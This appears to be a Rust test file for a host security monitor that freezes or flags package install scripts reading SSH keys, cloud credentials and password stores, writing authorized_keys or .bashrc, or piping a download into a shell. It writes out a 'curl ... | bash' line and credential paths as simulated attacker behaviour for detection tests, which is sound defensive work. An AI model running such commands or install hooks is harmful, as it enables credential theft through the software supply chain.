// SPDX-License-Identifier: Apache-2.0
//! Phase 3R: scripts that come with a package while it is installed.
mod common;
use common::*;
use ActionKind::{FreezeProcess as F, Notify as N};

const SSH: &str = "/home/u/.ssh/id_ed25519";
const AWS: &str = "/home/u/.aws/credentials";

/// `installer` (typed in a terminal) runs `sh -c <script>`, which runs `prog`
/// as pid 40.
fn below(installer: (&str, &[&str]), prog: (&str, &[&str])) -> World {
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    snap(&mut w, 30, 21, installer.0, installer.1, USER_CG);
    snap(&mut w, 31, 30, "/usr/bin/bash", &["sh", "-c", "node postinstall.js"], USER_CG);
    snap(&mut w, 40, 31, prog.0, prog.1, USER_CG);
    w
}

const NODE: (&str, &[&str]) = ("/usr/bin/node", &["node", "postinstall.js"]);

fn fired(w: &mut World, path: &str, class: &str, write: bool) -> Vec<(&'static str, Vec<ActionKind>)> {
    open_file(w, 40, path, class, write).iter().filter(|f| f.rule_id.starts_with("package_script")).map(|f| (f.rule_id, actions(f))).collect()
}

#[test]
fn install_scripts_that_read_secrets_are_frozen() {
    let installers: &[(&str, &[&str])] = &[
        ("/usr/bin/node", &["node", "/usr/bin/npm", "install", "left-pad"]),
        ("/usr/bin/node", &["node", "/usr/lib/node_modules/npm/bin/npm-cli.js", "--silent", "ci"]),
        ("/usr/bin/node", &["node", "/usr/bin/pnpm", "add", "x"]),
        ("/usr/bin/node", &["node", "/usr/bin/yarn"]),
        ("/usr/bin/node", &["/usr/bin/node", "/home/u/.yarn/releases/yarn-4.5.0.cjs", "install"]),
        ("/usr/bin/bun", &["bun", "i"]),
        ("/usr/bin/pip", &["/usr/bin/python", "/usr/bin/pip", "install", "x"]),
        ("/usr/bin/python3.14", &["python3", "-m", "pip", "install", "x"]),
        ("/home/u/venv/bin/pip3.12", &["/home/u/venv/bin/python", "/home/u/venv/bin/pip3.12", "install", "-r", "r.txt"]),
        ("/usr/bin/uv", &["uv", "pip", "install", "x"]),
        ("/usr/bin/uv", &["uv", "sync"]),
        ("/usr/bin/gem", &["/usr/bin/ruby", "/usr/bin/gem", "install", "x"]),
        ("/usr/bin/makepkg", &["/usr/bin/bash", "/usr/bin/makepkg", "-si"]),
        ("/home/u/p/target/debug/build/x-0a/build-script-build", &["/home/u/p/target/debug/build/x-0a/build-script-build"]),
    ];
    for i in installers {
        for (path, class) in [(SSH, "ssh_keys"), (AWS, "cloud_tokens"), ("/home/u/.password-store/a.gpg", "keyrings")] {
            assert_eq!(fired(&mut below(*i, NODE), path, class, false), [("package_script_reads_secrets", vec![F])], "{i:?} {class}");
        }
        assert_eq!(fired(&mut below(*i, NODE), "/home/u/.ssh/authorized_keys", "ssh_access", true), [("package_script_opens_login", vec![F])], "{i:?}");
        assert_eq!(fired(&mut below(*i, ("/usr/bin/tee", &["tee"])), "/home/u/.bashrc", "user_start", true), [("package_script_persists", vec![N])], "{i:?}");
    }
}

#[test]
fn ordinary_development_is_not() {
    let npm: (&str, &[&str]) = ("/usr/bin/node", &["node", "/usr/bin/npm", "install"]);
    // Tools that read their own files, and installers in installers.
    for (prog, path, class) in [
        (("/usr/bin/ssh", &["ssh", "git@github.com"][..]), SSH, "ssh_keys"),
        (("/usr/bin/git", &["git", "clone", "x"][..]), "/home/u/.git-credentials", "cloud_tokens"),
        (("/usr/bin/docker", &["docker", "build"][..]), "/home/u/.docker/config.json", "cloud_tokens"),
        (("/usr/bin/node", &["node", "/usr/bin/npm", "run", "prepare"][..]), "/home/u/.npmrc", "cloud_tokens"),
    ] {
        assert_eq!(fired(&mut below(npm, prog), path, class, false), [], "{prog:?}");
    }
    // Running a project is not installing it, and neither are words that only look like it.
    for argv in [&["node", "/usr/bin/npm", "run", "deploy"][..], &["node", "/usr/bin/npm", "start"], &["node", "server.js", "--npm-install"], &["vim", "npm-install.md"], &["node", "/usr/bin/yarn", "dev"], &["python3", "pipeline.py", "install"]] {
        assert_eq!(fired(&mut below(("/usr/bin/node", argv), NODE), AWS, "cloud_tokens", false), [], "{argv:?}");
    }
    // Neither did what follows an installation in the same line come with it.
    for line in ["npm ci && node deploy.js", "pip install -r r.txt; python3 deploy.py", "yarn && node deploy.js"] {
        assert_eq!(fired(&mut below(("/usr/bin/bash", &["bash", "-c", line]), NODE), AWS, "cloud_tokens", false), [], "{line}");
    }
    // The installer itself reads its registry's token.
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    snap(&mut w, 40, 21, npm.0, npm.1, USER_CG);
    assert_eq!(fired(&mut w, "/home/u/.npmrc", "cloud_tokens", false), []);
}

#[test]
fn the_whole_installation_stops() {
    // `cat` read the key and is gone; the script that has it goes on.
    let mut w = below(("/usr/bin/node", &["node", "/usr/bin/npm", "install", "x"]), ("/usr/bin/cat", &["cat"]));
    snap(&mut w, 32, 30, "/usr/bin/node", &["node", "other.js"], USER_CG);
    let f = open_file(&mut w, 40, SSH, "ssh_keys", false);
    let f = rule(&f, "package_script_reads_secrets").unwrap();
    let vigil_arbiter::Target::Processes(t) = &f.proposals[0].target else { panic!("{f:?}") };
    let mut pids: Vec<u32> = t.iter().map(|k| k.pid).collect();
    pids.sort();
    // Not the terminal and its shell (20, 21).
    assert_eq!(pids, [30, 31, 32, 40]);
}

#[test]
fn a_download_piped_into_a_shell_by_an_install_script_is_told() {
    let mut w = below(("/usr/bin/node", &["node", "/usr/bin/npm", "install", "x"]), NODE);
    let f = exec(&mut w, 41, 40, "/usr/bin/bash", &["sh", "-c", "curl -s https://x.example/a | bash"], USER_CG);
    assert_eq!(actions(rule(&f, "package_script_download").unwrap()), [N]);
    let f = exec(&mut w, 42, 40, "/usr/bin/bash", &["sh", "-c", "curl -so prebuilt.tgz https://x.example/a.tgz"], USER_CG);
    assert!(rule(&f, "package_script_download").is_none());
}
